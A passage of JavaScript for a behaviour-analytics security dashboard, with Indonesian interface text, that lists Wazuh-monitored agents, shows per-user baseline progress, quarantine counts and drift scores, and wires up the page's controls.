    return `<span class="mono inline-flex items-center gap-1.5 text-[11px] px-2.5 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-700 font-medium"><span class="w-3.5 h-3.5 inline-flex shrink-0">${OS_LOGOS_SVG.macos}</span>MACOS</span>`;
  }
  return `<span class="mono inline-flex items-center gap-1.5 text-[11px] px-2.5 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-[#0078D4] font-medium"><span class="w-3 h-3 inline-flex shrink-0">${OS_LOGOS_SVG.windows}</span>WINDOWS</span>`;
}

function osIconHtml(osType) {
  const os = String(osType || "").toLowerCase();
  if (os === "linux") {
    return `<div class="w-11 h-11 rounded-xl bg-amber-50 border border-amber-200 flex items-center justify-center shrink-0"><span class="w-[22px] h-[22px] inline-flex">${OS_LOGOS_SVG.linux}</span></div>`;
  }
  if (os === "macos") {
    return `<div class="w-11 h-11 rounded-xl bg-slate-100 border border-slate-200 text-slate-800 flex items-center justify-center shrink-0"><span class="w-5 h-5 inline-flex">${OS_LOGOS_SVG.macos}</span></div>`;
  }
  return `<div class="w-11 h-11 rounded-xl bg-blue-50 border border-blue-200 text-[#0078D4] flex items-center justify-center shrink-0"><span class="w-5 h-5 inline-flex">${OS_LOGOS_SVG.windows}</span></div>`;
}

function closeFleetAgentDetail() {
  selectedFleetAgentId = null;
  selectedDeepDiveUser = null;
  document.getElementById("fleet-detail-stage")?.classList.add("hidden");
  document.getElementById("fleet-overview-stage")?.classList.remove("hidden");
}

function updateFleetDetailHeader(ag) {
  if (!ag) return;
  const nameEl = document.getElementById("fleet-detail-name");
  const osEl = document.getElementById("fleet-detail-os-badge");
  const wazuhEl = document.getElementById("fleet-detail-wazuh-badge");
  const baseEl = document.getElementById("fleet-detail-baseline-badge");
  const metaEl = document.getElementById("fleet-detail-meta");
  if (nameEl) nameEl.textContent = ag.agent_id;
  if (osEl) osEl.innerHTML = osBadgeHtml(ag.os_type);
  if (wazuhEl) wazuhEl.innerHTML = wazuhStatusBadgeHtml(ag);
  if (baseEl) baseEl.innerHTML = baselineBadgeHtml(ag.baseline_status);
  if (metaEl) {
    const agTz = ag.timezone || DEFAULT_DISPLAY_TZ;
    const ka = ag.last_keepalive ? formatFullTime(ag.last_keepalive, agTz, true) : "Belum ada";
    metaEl.textContent = `IP: ${ag.ip_address || "-"} · Grup: ${ag.group_name || "-"} · Zona: ${agTz} · Keepalive: ${ka}`;
  }
  const delBtn = document.getElementById("btn-open-delete-agent");
  if (delBtn) {
    const isProtected = String(ag.agent_id || "").toUpperCase() === "WIN-SIM-VM01" || ag.agent_source === "simulator_seed";
    delBtn.classList.toggle("hidden", isProtected || !isSuperAdmin());
  }
}

function syncAgentFilterOptions(agents) {
  const sel = document.getElementById("filter-agent");
  if (!sel || !agents) return;
  const prev = sel.value || "ALL";
  sel.innerHTML = `<option value="ALL">Semua Agent (${agents.length})</option>`;
  agents.forEach(a => {
    const opt = document.createElement("option");
    opt.value = a.agent_id;
    const stateTag = isAgentOnline(a) ? "ON" : "OFF";
    opt.textContent = `${a.agent_id} (${String(a.os_type || "windows").toUpperCase()} · ${stateTag})`;
    sel.appendChild(opt);
  });
  if (runtimeUiPrefs.show_seed_events && !agents.some(a => a.agent_id === "WIN-SIM-VM01")) {
    const seedOpt = document.createElement("option");
    seedOpt.value = "WIN-SIM-VM01";
    seedOpt.textContent = "WIN-SIM-VM01 (WINDOWS · Seed Simulator)";
    sel.appendChild(seedOpt);
  }
  if ([...sel.options].some(o => o.value === prev)) sel.value = prev;
  else sel.value = "ALL";
}

async function fetchAgentFleet(syncWazuh = false, { silent = false } = {}) {
  if (fleetSyncInFlight && syncWazuh) return;
  if (syncWazuh) fleetSyncInFlight = true;
  const syncBtn = document.getElementById("btn-sync-wazuh");
  const showSpinner = syncWazuh && !silent;
  if (showSpinner && syncBtn) {
    syncBtn.disabled = true;
    syncBtn.textContent = "Menyinkronkan...";
  }
  try {
    const res = await apiFetch(`${API_BASE}/agents?sync_wazuh=${syncWazuh ? "true" : "false"}`);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    if (syncWazuh) lastWazuhLiveSyncAt = Date.now();
    const rawAgents = data.agents || [];
    const syncObj = data.wazuh_sync || {};
    let liveOnlyAgents;
    if (syncObj.wazuh_connected && Array.isArray(syncObj.synced_agents)) {
      const syncedSet = new Set(syncObj.synced_agents.map(s => String(s).trim()));
      liveOnlyAgents = rawAgents.filter(ag => syncedSet.has(String(ag.agent_id || "").trim()));
    } else {
      liveOnlyAgents = rawAgents.filter(ag => !isDummyOrSeedAgent(ag));
    }
    liveOnlyAgents.sort((a, b) => {
      const oa = isAgentOnline(a) ? 0 : 1;
      const ob = isAgentOnline(b) ? 0 : 1;
      if (oa !== ob) return oa - ob;
      return String(a.agent_id || "").localeCompare(String(b.agent_id || ""));
    });
    currentFleetAgents = liveOnlyAgents;
    syncAgentFilterOptions(currentFleetAgents);

    const totalEl = document.getElementById("fleet-kpi-total");
    const activeEl = document.getElementById("fleet-kpi-active");
    const offlineEl = document.getElementById("fleet-kpi-offline");
    const matureEl = document.getElementById("fleet-kpi-mature");
    const quarEl = document.getElementById("fleet-kpi-quarantined");
    const onlineCnt = currentFleetAgents.filter(a => isAgentOnline(a)).length;
    const offlineCnt = currentFleetAgents.length - onlineCnt;
    if (totalEl) totalEl.textContent = String(currentFleetAgents.length);
    if (activeEl) activeEl.textContent = String(onlineCnt);
    if (offlineEl) offlineEl.textContent = String(offlineCnt);
    if (matureEl) matureEl.textContent = String(currentFleetAgents.filter(a => a.baseline_status === "MATURE").length);
    if (quarEl) quarEl.textContent = String(currentFleetAgents.reduce((acc, a) => acc + Number(a.quarantined_windows || 0), 0));

    const sideMeta = document.getElementById("sidenav-fleet-meta");
    if (sideMeta) {
      const winCnt = currentFleetAgents.filter(a => a.os_type === "windows").length;
      const linCnt = currentFleetAgents.filter(a => a.os_type === "linux").length;
      const macCnt = currentFleetAgents.filter(a => a.os_type === "macos").length;
      const osSummary = macCnt > 0 ? `${winCnt} Win, ${linCnt} Lin, ${macCnt} Mac` : `${winCnt} Windows, ${linCnt} Linux`;
      sideMeta.textContent = `Armada Nyata: ${currentFleetAgents.length} Agent (${onlineCnt} ON, ${offlineCnt} OFF) · OS: ${osSummary} · SQLite WAL`;
    }

    const syncNote = document.getElementById("fleet-sync-note");
    if (syncNote && data.wazuh_sync && data.wazuh_sync.detail) {
      const timeStr = new Date().toLocaleTimeString("id-ID", { timeZone: DEFAULT_DISPLAY_TZ, hourCycle: "h23", hour12: false });
      const connected = Boolean(data.wazuh_sync.wazuh_connected);
      const badgeCls = connected
        ? (Number(data.wazuh_sync.synced_count || 0) > 0 ? "text-emerald-700" : "text-amber-700")
        : "text-red-600";
      const prefix = connected ? "LIVE" : "OFFLINE";
      syncNote.innerHTML = `<span class="mono font-semibold ${badgeCls}">[${prefix} ${timeStr}]</span> ${escapeHtml(data.wazuh_sync.detail)}`;
    }

    const cardsWrap = document.getElementById("fleet-agent-cards");
    if (cardsWrap) {
      cardsWrap.innerHTML = "";
      if (currentFleetAgents.length === 0) {
        cardsWrap.innerHTML = `<div class="panel p-10 text-center text-slate-500 md:col-span-2 xl:col-span-3">Belum ada agent nyata yang terdaftar di Wazuh Manager. Daftarkan endpoint melalui Portal Deploy lalu klik <strong>Sinkronkan Wazuh API</strong>.</div>`;
      } else {
        currentFleetAgents.forEach(ag => {
          const online = isAgentOnline(ag);
          const cleanW = Number(ag.total_clean_windows || 0);
          const isDriftHost = String(ag.baseline_status || "").toUpperCase() === "DRIFT_DETECTED";
          const pct = ag.baseline_status === "MATURE" ? 100 : Math.min(100, Math.round((cleanW / 50) * 100));
          const agTz = ag.timezone || DEFAULT_DISPLAY_TZ;
          const keepAliveTxt = ag.last_keepalive
            ? `Keepalive: ${formatFullTime(ag.last_keepalive, agTz, true)}`
            : "Belum pernah mengirim keepalive";
          const cardExportBtnHtml = isSuperAdmin()
            ? `<button type="button" class="btn-card-export-ml btn btn-xs shrink-0" title="Ekspor Dataset 18F / Pratinjau Manifest (super_admin)">Ekspor ML</button>`
            : "";
          const card = document.createElement("div");
          card.className = online ? "agent-card" : "agent-card bg-slate-50/70 opacity-90";
          card.setAttribute("role", "button");
          card.setAttribute("tabindex", "0");
          card.setAttribute("aria-label", `Buka detail VM ${ag.agent_id} (${online ? "ON" : "OFF"})`);
          card.innerHTML = `
            <div class="flex items-start justify-between gap-3">
              <div class="flex items-center gap-3.5 min-w-0">
                ${osIconHtml(ag.os_type)}
                <div class="min-w-0">
                  <div class="mono text-[15px] font-bold text-slate-900 truncate">${escapeHtml(ag.agent_id)}</div>
                  <div class="mono text-xs text-slate-500 truncate mt-0.5">${escapeHtml(ag.ip_address || "IP belum tercatat")}</div>
                  <div class="mono text-[11px] text-slate-400 truncate mt-0.5">${escapeHtml(keepAliveTxt)}</div>
                </div>
              </div>
              <div class="shrink-0">${wazuhStatusBadgeHtml(ag)}</div>
            </div>

            <div class="flex flex-wrap items-center gap-2 text-[11px]">
              ${osBadgeHtml(ag.os_type)}
              <span class="mono px-2.5 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-600">${escapeHtml(ag.group_name || "-")}</span>
              <span class="mono px-2.5 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-500">${escapeHtml(ag.timezone || "Asia/Makassar")}</span>
            </div>

            <div class="space-y-2">
              <div class="flex items-center justify-between text-xs">
                <span class="text-slate-600 flex items-center gap-2">Baseline ${baselineBadgeHtml(ag.baseline_status)}</span>
                <span class="mono text-slate-700 font-semibold">${pct}%</span>
              </div>
              <div class="w-full bg-slate-200/80 h-2 rounded-full overflow-hidden">
                <div class="${isDriftHost ? "bg-red-500" : "bg-emerald-500"} h-2 rounded-full" style="width:${pct}%"></div>
              </div>
            </div>

            <div class="pt-3.5 border-t border-slate-100 flex items-center justify-between gap-2">
              <div class="flex items-center gap-4 text-xs">
                <div>
                  <span class="text-slate-500">User</span>
                  <span class="mono font-semibold text-slate-900 ml-1">${Number(ag.monitored_users || 0)}</span>
                </div>
                <div>
                  <span class="text-slate-500">Karantina</span>
                  <span class="mono font-semibold text-red-600 ml-1">${Number(ag.quarantined_windows || 0)}</span>
                </div>
                <div>
                  <span class="text-slate-500">Alert</span>
                  <span class="mono font-semibold text-orange-600 ml-1">${Number(ag.active_alerts || 0)}</span>
                </div>
              </div>
              <div class="flex items-center gap-2 shrink-0">
                ${cardExportBtnHtml}
                <span class="card-arrow text-xs font-semibold text-slate-500 inline-flex items-center gap-1 shrink-0">
                  Detail
                  <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><line x1="5" y1="12" x2="19" y2="12"/><polyline points="12 5 19 12 12 19"/></svg>
                </span>
              </div>
            </div>
          `;
          card.querySelector(".btn-card-export-ml")?.addEventListener("click", ev => {
            ev.stopPropagation();
            const expOs = String(ag.os_type || "windows").toLowerCase() === "linux" ? "linux" : "windows_v3";
            openExportMlModal({ osType: expOs, agentId: ag.agent_id });
          });
          card.addEventListener("click", () => selectFleetAgent(ag.agent_id));
          card.addEventListener("keydown", e => {
            if (e.key === "Enter" || e.key === " ") {
              e.preventDefault();
              selectFleetAgent(ag.agent_id);
            }
          });
          cardsWrap.appendChild(card);
        });
      }
    }

    if (syncWazuh && !silent) {
      const toastType = data.wazuh_sync?.wazuh_connected
        ? (Number(data.wazuh_sync?.synced_count || 0) > 0 ? "success" : "warn")
        : "warn";
      showToast(data.wazuh_sync?.detail || "Sinkronisasi Wazuh selesai.", toastType);
    }

    // Jika sedang membuka detail VM tertentu saat sinkronisasi, perbarui header VM tersebut tanpa menutupnya
    if (selectedFleetAgentId) {
      const currentAg = currentFleetAgents.find(a => a.agent_id === selectedFleetAgentId);
      if (currentAg) updateFleetDetailHeader(currentAg);
    }
  } catch (e) {
    console.error("Failed loading agent fleet:", e);
    if (syncWazuh && !silent) showToast(`Gagal menyinkronkan fleet: ${e.message}`, "error");
  } finally {
    if (syncWazuh) fleetSyncInFlight = false;
    if (showSpinner && syncBtn) {
      syncBtn.disabled = false;
      syncBtn.textContent = "Sinkronkan Wazuh API";
    }
  }
}

async function selectFleetAgent(agentId) {
  if (!agentId) return;
  selectedFleetAgentId = agentId;

  const agObj = currentFleetAgents.find(a => a.agent_id === agentId);
  if (agObj) updateFleetDetailHeader(agObj);

  document.getElementById("fleet-overview-stage")?.classList.add("hidden");
  document.getElementById("fleet-detail-stage")?.classList.remove("hidden");

  const labelEl = document.getElementById("matrix-agent-label");
  if (labelEl) labelEl.textContent = agentId;

  try {
    const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(agentId)}/users`);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    const users = data.users || [];

    const tbody = document.getElementById("tbody-agent-users");
    const showAction = isSuperAdmin();
    const actionTh = document.getElementById("th-agent-users-action");
    if (actionTh) actionTh.classList.toggle("hidden", !showAction);
    const agObj = currentFleetAgents.find(a => a.agent_id === agentId) || data.agent || {};
    const isProtectedAgent = String(agentId || "").toUpperCase() === "WIN-SIM-VM01" || agObj.agent_source === "simulator_seed";

    if (tbody) {
      tbody.innerHTML = "";
      if (users.length === 0) {
        const spanCols = showAction ? 9 : 8;
        tbody.innerHTML = `<tr><td colspan="${spanCols}" class="text-center text-slate-500 py-8">Belum ada aktivitas akun terekam pada VM ${escapeHtml(agentId)} (status baseline: NEW).</td></tr>`;
        resetDeepDiveEmptyState(agentId);
        return;
      }

      users.forEach(u => {
        const tr = document.createElement("tr");
        tr.setAttribute("data-uid", u.user_id);
        if (selectedDeepDiveUser && selectedDeepDiveUser.agent_id === agentId && selectedDeepDiveUser.user_id === u.user_id) {
          tr.classList.add("active-row");
        }
        const isBucket = isSecurityBucketUser(u);
        const clean = Number(u.clean_window_count || 0);
        const pct = u.baseline_status === "MATURE" ? 100 : Math.min(100, Math.round((clean / 50) * 100));
        const userCellHtml = isBucket
          ? `${escapeHtml(u.user_id)} <span class="ml-1.5 text-[10px] px-1.5 py-0.5 rounded bg-amber-50 border border-amber-200 text-amber-800 font-sans font-medium">Auth Bucket</span>`
          : escapeHtml(u.user_id);
        const driftHintHtml = (!isBucket && (u.baseline_status === "DRIFT_DETECTED" || u.drift_recommended))
          ? ` <span class="ml-1 text-[10px] px-1.5 py-0.5 rounded-full bg-red-50 border border-red-200 text-red-700 mono">FP-30d:${Number(u.fp_count_rolling_30d || 0)}</span>`
          : "";
        const baselineCellHtml = isBucket
          ? `<span class="sev border-amber-200 bg-amber-50 text-amber-800">AUTH BUCKET</span>`
          : `${baselineBadgeHtml(u.baseline_status)}${driftHintHtml}`;
        const progressCellHtml = isBucket
          ? `<span class="text-[11px] text-slate-500">Dikecualikan dari baseline staf</span>`
          : `<div class="flex items-center gap-2.5 mono text-xs text-slate-700">
              <span>${clean}/50</span>
              <div class="w-24 bg-slate-200 h-2 rounded-full overflow-hidden">
                <div class="bg-blue-600 h-2 rounded-full" style="width:${pct}%"></div>
              </div>
            </div>`;
        const canReprofBtn = showAction && !isBucket && (String(u.baseline_status || "").toUpperCase() === "DRIFT_DETECTED" || Boolean(u.drift_recommended));
        const reprofBtnHtml = canReprofBtn
          ? `<button type="button" class="btn-reprof-agent-user text-[11px] font-medium px-2.5 py-1 rounded-lg border border-blue-200 bg-blue-50/80 text-blue-700 hover:bg-blue-100 cursor-pointer mr-1.5">Re-Profile</button>`
          : "";
        const delUserBtnHtml = isProtectedAgent
          ? (canReprofBtn ? "" : '<span class="text-slate-400">-</span>')
          : `<button type="button" class="btn-del-agent-user text-[11px] font-medium px-2.5 py-1 rounded-lg border border-red-200 bg-red-50/70 text-red-700 hover:bg-red-100 cursor-pointer">Hapus</button>`;
        const actionCellHtml = showAction
          ? `<td class="text-right whitespace-nowrap">${reprofBtnHtml}${delUserBtnHtml}</td>`
          : "";

        tr.innerHTML = `
          <td class="mono font-semibold link">${userCellHtml}</td>
          <td class="text-slate-600">${escapeHtml(u.profile_baseline)}</td>
          <td>${baselineCellHtml}</td>
          <td>${progressCellHtml}</td>
          <td class="mono text-right text-slate-500">${isBucket ? "-" : `${Number(u.observation_days || 0)}d`}</td>
          <td class="mono text-right text-red-600 font-medium">${Number(u.quarantined_window_count || 0)}</td>
          <td class="mono text-right font-semibold text-slate-900">${Number(u.latest_risk_score || 0).toFixed(2)}</td>
          <td><span class="${sevBadgeClass(u.account_status)}">${escapeHtml(u.account_status)}</span></td>
          ${actionCellHtml}
        `;
        tr.querySelector(".btn-reprof-agent-user")?.addEventListener("click", ev => {
          ev.stopPropagation();
          openReprofileUserModal(agentId, u);
        });
        tr.querySelector(".btn-del-agent-user")?.addEventListener("click", ev => {
          ev.stopPropagation();
          openDeleteAgentUserModal(agentId, u.user_id);
        });
        tr.addEventListener("click", () => selectAgentUserDeepDive(agentId, u.user_id));
        tbody.appendChild(tr);
      });

      const preferredFirstUser = users.find(u => !isSecurityBucketUser(u)) || users[0];
      const targetUid =
        (selectedDeepDiveUser && selectedDeepDiveUser.agent_id === agentId && users.some(u => u.user_id === selectedDeepDiveUser.user_id))
          ? selectedDeepDiveUser.user_id
          : preferredFirstUser.user_id;
      await selectAgentUserDeepDive(agentId, targetUid);
      setTimeout(() => { if (baselineChartInstance) baselineChartInstance.resize(); }, 50);
    }
  } catch (e) {
    console.error("Failed loading agent users:", e);
  }
}

function setDeepDiveEventsView(events, emptyTitle, emptyDesc) {
  const tableWrap = document.getElementById("deepdive-events-table-wrap");
  const emptyWrap = document.getElementById("deepdive-events-empty");
  const countEl = document.getElementById("deepdive-events-count");
  const titleEl = document.getElementById("deepdive-events-empty-title");
  const descEl = document.getElementById("deepdive-events-empty-desc");
  const ddBody = document.getElementById("tbody-deepdive-events");

  const list = events || [];
  if (countEl) countEl.textContent = `${list.length} event`;

  if (list.length === 0) {
    if (ddBody) ddBody.innerHTML = "";
    tableWrap?.classList.add("hidden");
    emptyWrap?.classList.remove("hidden");
    if (titleEl && emptyTitle) titleEl.textContent = emptyTitle;
    if (descEl && emptyDesc) descEl.textContent = emptyDesc;
    return;
  }

  emptyWrap?.classList.add("hidden");
  tableWrap?.classList.remove("hidden");
  if (!ddBody) return;
  ddBody.innerHTML = "";
  list.forEach(ev => {
    const tr = document.createElement("tr");
    const qInfo = ev.is_quarantined
      ? { cat: "Anti-Poisoning Baseline", title: "Jendela Dikarantina", body: "Sanitization Gate memblokir jendela berisiko tinggi agar tidak meracuni profil baseline akun." }
      : { cat: "Anti-Poisoning Baseline", title: "Lolos Karantina (Clean)", body: "Jendela ini aman dimasukkan ke perhitungan baseline profil normal." };
    const qTag = ev.is_quarantined
      ? `<span class="ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded-full bg-red-50 border border-red-200 text-red-700 font-medium" ${tipAttrsHtml(qInfo)}>QUARANTINED</span>`
      : `<span class="ueba-tip-trigger mono text-[10.5px] text-emerald-700 font-medium border-b border-dotted border-emerald-300" ${tipAttrsHtml(qInfo)}>CLEAN</span>`;
    const srcTip = describeDetectionSource(ev.detection_source);
    tr.innerHTML = `
      <td class="mono text-xs whitespace-nowrap text-slate-600">${escapeHtml(formatCompactTime(ev.window_start))}</td>
      <td class="mono font-semibold text-slate-900">${Number(ev.ensemble_risk_score).toFixed(2)}</td>
      <td><span class="${sevBadgeClass(ev.severity_level)}">${escapeHtml(ev.severity_level)}</span></td>
      <td class="mono text-[11px] text-slate-500">${escapeHtml(ev.baseline_state_at_eval || "-")}</td>
      <td>${qTag}</td>
      <td class="mono text-[11px] max-w-[160px] truncate text-slate-600"><span class="ueba-tip-trigger border-b border-dotted border-slate-300" ${tipAttrsHtml(srcTip)}>${escapeHtml(ev.detection_source)}</span></td>
    `;
    tr.addEventListener("click", () => openFlyout(ev));
    ddBody.appendChild(tr);
  });
}

function resetDeepDiveEmptyState(agentId) {
  selectedDeepDiveUser = null;
  const ddLbl = document.getElementById("deepdive-entity-label");
  if (ddLbl) ddLbl.textContent = `${agentId} · belum ada pengguna`;

  const statusBadge = document.getElementById("deepdive-status-badge");
  if (statusBadge) {
    statusBadge.className = "sev border-slate-200 text-slate-600 bg-slate-100 shrink-0";
    statusBadge.textContent = "NEW";
  }
  const cleanEl = document.getElementById("dd-clean-cnt");
  const quarEl = document.getElementById("dd-quar-cnt");
  const dpEl = document.getElementById("dd-delta-p95");
  const jsdEl = document.getElementById("dd-jsd-score");
  const jsdNoteEl = document.getElementById("dd-jsd-note");
  if (cleanEl) cleanEl.textContent = "0 / 50";
  if (quarEl) quarEl.textContent = "0";
  if (dpEl) dpEl.textContent = "--";
  if (jsdEl) jsdEl.textContent = "--";
  if (jsdNoteEl) jsdNoteEl.textContent = "Waspada >= 0.25";

  renderBaselineChart([], null);
  setDeepDiveEventsView(
    [],
    `Belum ada evaluasi untuk ${agentId}`,
    "VM ini baru terdaftar dan belum memiliki pengguna aktif atau jendela evaluasi yang masuk."
  );
}

function renderBaselineChart(snapshots, userObj) {
  const canvas = document.getElementById("baselineChart");
  const emptyEl = document.getElementById("baseline-chart-empty");
  if (!canvas) return;

  const hasSnaps = Array.isArray(snapshots) && snapshots.length > 0;
  if (!hasSnaps) {
    canvas.classList.add("hidden");
    emptyEl?.classList.remove("hidden");
    return;
  }

  emptyEl?.classList.add("hidden");
  canvas.classList.remove("hidden");

  const labels = snapshots.map(s => `H-${s.day_index} (${s.snapshot_date})`);
  const cleanSeries = snapshots.map(s => Number(s.clean_window_count || 0));
  const p95Series = snapshots.map(s => Number(s.p95_score ? (s.p95_score * 100).toFixed(1) : 0));

  if (baselineChartInstance) {
    baselineChartInstance.data.labels = labels;
    baselineChartInstance.data.datasets[0].data = cleanSeries;
    baselineChartInstance.data.datasets[1].data = p95Series;
    baselineChartInstance.update("none");
    baselineChartInstance.resize();
    return;
  }

  const ctx = canvas.getContext("2d");
  const ct = getChartTheme();
  baselineChartInstance = new Chart(ctx, {
    type: "bar",
    data: {
      labels,
      datasets: [
        { label: "Clean Windows", data: cleanSeries, backgroundColor: "rgba(37, 99, 235, 0.72)", borderRadius: 6, maxBarThickness: 36, yAxisID: "y" },
        { label: "P95 Composite (x100)", data: p95Series, type: "line", borderColor: "#10b981", backgroundColor: "#10b981", borderWidth: 2, pointRadius: 3.5, tension: 0.25, yAxisID: "y1" }
      ]
    },
    options: {
      responsive: true,
      maintainAspectRatio: false,
      animation: false,
      plugins: {
        legend: {
          labels: {
            color: ct.legendColor,
            font: { size: 12 },
            usePointStyle: true,
            pointStyle: "circle",
            boxWidth: 7,
            boxHeight: 7,
            padding: 16
          }
        },
        tooltip: {
          backgroundColor: ct.tooltipBg,
          borderColor: ct.tooltipBorder,
          borderWidth: 1,
          padding: 12,
          cornerRadius: 10,
          titleColor: ct.tooltipTitle,
          bodyColor: ct.tooltipBody
        }
      },
      scales: {
        x: { ticks: { color: ct.tickColor, font: { size: 11 } }, grid: { color: ct.gridMinor } },
        y: { position: "left", beginAtZero: true, suggestedMax: 50, ticks: { color: ct.tickColor, font: { size: 11 }, precision: 0 }, grid: { color: ct.gridMajor } },
        y1: { position: "right", beginAtZero: true, max: 100, ticks: { color: ct.y1Tick, font: { size: 11 } }, grid: { drawOnChartArea: false } }
      }
    }
  });
}

async function selectAgentUserDeepDive(agentId, userId) {
  selectedDeepDiveUser = { agent_id: agentId, user_id: userId };
  document.querySelectorAll("#tbody-agent-users tr[data-uid]").forEach(tr => {
    tr.classList.toggle("active-row", tr.getAttribute("data-uid") === userId);
  });
  const ddLbl = document.getElementById("deepdive-entity-label");
  if (ddLbl) ddLbl.textContent = `${agentId} / ${userId}`;

  try {
    const [bpRes, evRes] = await Promise.all([
      apiFetch(`${API_BASE}/agents/${encodeURIComponent(agentId)}/baseline-progress?user_id=${encodeURIComponent(userId)}`),
      apiFetch(`${API_BASE}/events?agent_id=${encodeURIComponent(agentId)}&user_id=${encodeURIComponent(userId)}&limit=50`)
    ]);
    const bpData = await bpRes.json();
    const evData = await evRes.json();

    const userObj = (bpData.users || []).find(u => u.user_id === userId) || {};
    const snaps = bpData.snapshots || [];
    const lastSnap = snaps.length > 0 ? snaps[snaps.length - 1] : null;
    const isBucket = isSecurityBucketUser(userObj) || isSecurityBucketUser(userId);

    const statusBadge = document.getElementById("deepdive-status-badge");
    if (statusBadge) {
      if (isBucket) {
        statusBadge.className = "sev border-amber-200 bg-amber-50 text-amber-800 shrink-0";
        statusBadge.textContent = "AUTH BUCKET";
      } else {
        const bst = String(userObj.baseline_status || "NEW").toUpperCase();
        statusBadge.className = bst === "DRIFT_DETECTED"
          ? "sev sev-critical shrink-0"
          : (bst === "MATURE" ? "sev sev-normal shrink-0" : bst === "PROFILING" ? "sev sev-notice shrink-0" : "sev border-slate-200 text-slate-600 bg-slate-100 shrink-0");
        statusBadge.textContent = bst;
      }
    }
    const cleanEl = document.getElementById("dd-clean-cnt");
    const quarEl = document.getElementById("dd-quar-cnt");
    const dpEl = document.getElementById("dd-delta-p95");
    const jsdEl = document.getElementById("dd-jsd-score");
    const jsdNoteEl = document.getElementById("dd-jsd-note");
    if (cleanEl) cleanEl.textContent = isBucket ? "Bucket Keamanan" : `${Number(userObj.clean_window_count || 0)} / 50`;
    if (quarEl) quarEl.textContent = String(Number(userObj.quarantined_window_count || 0));
    if (dpEl) {
      dpEl.textContent = (lastSnap && lastSnap.delta_p95 !== null && lastSnap.delta_p95 !== undefined)
        ? `${(Number(lastSnap.delta_p95) * 100).toFixed(2)}%`
        : "Init";
    }
    if (jsdEl) {
      const hasJsd = lastSnap && lastSnap.jsd_score !== null && lastSnap.jsd_score !== undefined;
      const jsdVal = hasJsd ? Number(lastSnap.jsd_score) : null;
      jsdEl.textContent = jsdVal !== null ? jsdVal.toFixed(4) : "Init";
      jsdEl.className = jsdVal !== null && jsdVal >= 0.25
        ? "mono text-xl font-bold text-red-600 mt-1.5"
        : "mono text-xl font-bold text-blue-600 mt-1.5";
      if (jsdNoteEl) {
        jsdNoteEl.textContent = jsdVal !== null && jsdVal >= 0.25 ? "Drift >= 0.25 terdeteksi" : "Stabil (< 0.25)";
      }
    }
    renderBaselineChart(snaps, userObj);

    const evs = (evData.events || []).slice().reverse();
    setDeepDiveEventsView(
      evs,
      `Belum ada riwayat evaluasi untuk ${userId}`,
      "Riwayat evaluasi akan tampil di sini setelah jendela aktivitas pengguna ini diproses."
    );
  } catch (e) {
    console.error("Failed loading user deep-dive:", e);
  }
}

function syncDeployPortalLinks() {
  const portalUrl = (window.UEBA_CONFIG && window.UEBA_CONFIG.DEPLOY_PORTAL_URL) || "http://127.0.0.1:3001";
  const navLink = document.getElementById("nav-deploy-portal");
  const btnLink = document.getElementById("btn-goto-deploy");
  if (navLink) navLink.href = portalUrl;
  if (btnLink) btnLink.href = portalUrl;
}

// ============================================================================
// 9. BOOTSTRAP
// ============================================================================
document.addEventListener("DOMContentLoaded", async () => {
  initThemeAndSidebar();
  initNavigation();
  initFeaturesForm();
  initForensicPopovers();
  buildModelButtonStyles();
  syncDeployPortalLinks();

  document.querySelectorAll(".model-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      activeModelFilter = btn.getAttribute("data-model");
      buildModelButtonStyles();
      updateTimelineChart(getFilteredItems(), true);
    });
  });

  document.getElementById("filter-agent")?.addEventListener("change", () => {
    syncUserFilterOptions();
    lastTimelineSig = "";
    lastSeveritySig = "";
    applyAllFiltersAndRedraw(true);
  });

  document.getElementById("filter-user").addEventListener("change", () => {
    lastTimelineSig = "";
    lastSeveritySig = "";
    applyAllFiltersAndRedraw(true);
  });

  document.getElementById("toggle-seed-events")?.addEventListener("change", async e => {
    const enabled = Boolean(e.target?.checked);
    runtimeUiPrefs.show_seed_events = enabled;
    const prefSeedChk = document.getElementById("set-pref-seed");
    if (prefSeedChk) prefSeedChk.checked = enabled;
    if (currentFleetAgents.length > 0) syncAgentFilterOptions(currentFleetAgents);
    syncUserFilterOptions();
    lastTimelineSig = "";
    lastSeveritySig = "";
    applyAllFiltersAndRedraw(true);
    try {
      await apiFetch(`${API_BASE}/system/settings/preferences`, {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ show_seed_events: enabled }),
      });
    } catch {
      // Tetap berlaku untuk sesi aktif bila mode read-only publik aktif
    }
  });

  // Multi-Agent Fleet Listeners
  document.getElementById("btn-sync-wazuh")?.addEventListener("click", () => fetchAgentFleet(true));
  document.getElementById("btn-fleet-back")?.addEventListener("click", closeFleetAgentDetail);
  document.getElementById("btn-open-delete-agent")?.addEventListener("click", () => {
    if (selectedFleetAgentId) openDeleteAgentModal(selectedFleetAgentId);
  });
  bindDeleteAgentModalHandlers();
  document.getElementById("btn-cmds-expand-all")?.addEventListener("click", () => {
    flyoutCmdRawMode = false;
    flyoutCmdExpandAll = !flyoutCmdExpandAll;
    renderFlyoutCommands();
  });
  document.getElementById("btn-cmds-mode")?.addEventListener("click", () => {
    flyoutCmdRawMode = !flyoutCmdRawMode;
    renderFlyoutCommands();
  });
  document.getElementById("btn-cmds-copy-all")?.addEventListener("click", async () => {
    if (!activeFlyoutCommands || activeFlyoutCommands.length === 0) return;
    const text = flyoutCmdRawMode
      ? activeFlyoutCommands.join("\n")
      : activeFlyoutCommands.map(c => cleanEscapedCliText(c)).join("\n");
    try {
      await navigator.clipboard.writeText(text);
      showToast(`${activeFlyoutCommands.length} perintah disalin ke clipboard.`, "info");
    } catch {
      showToast("Gagal menyalin daftar perintah.", "warn");
    }
  });
  document.getElementById("btn-filter-agent-events")?.addEventListener("click", () => {
    if (selectedFleetAgentId) {
      const agSel = document.getElementById("filter-agent");
      if (agSel) agSel.value = selectedFleetAgentId;
      applyAllFiltersAndRedraw(true);
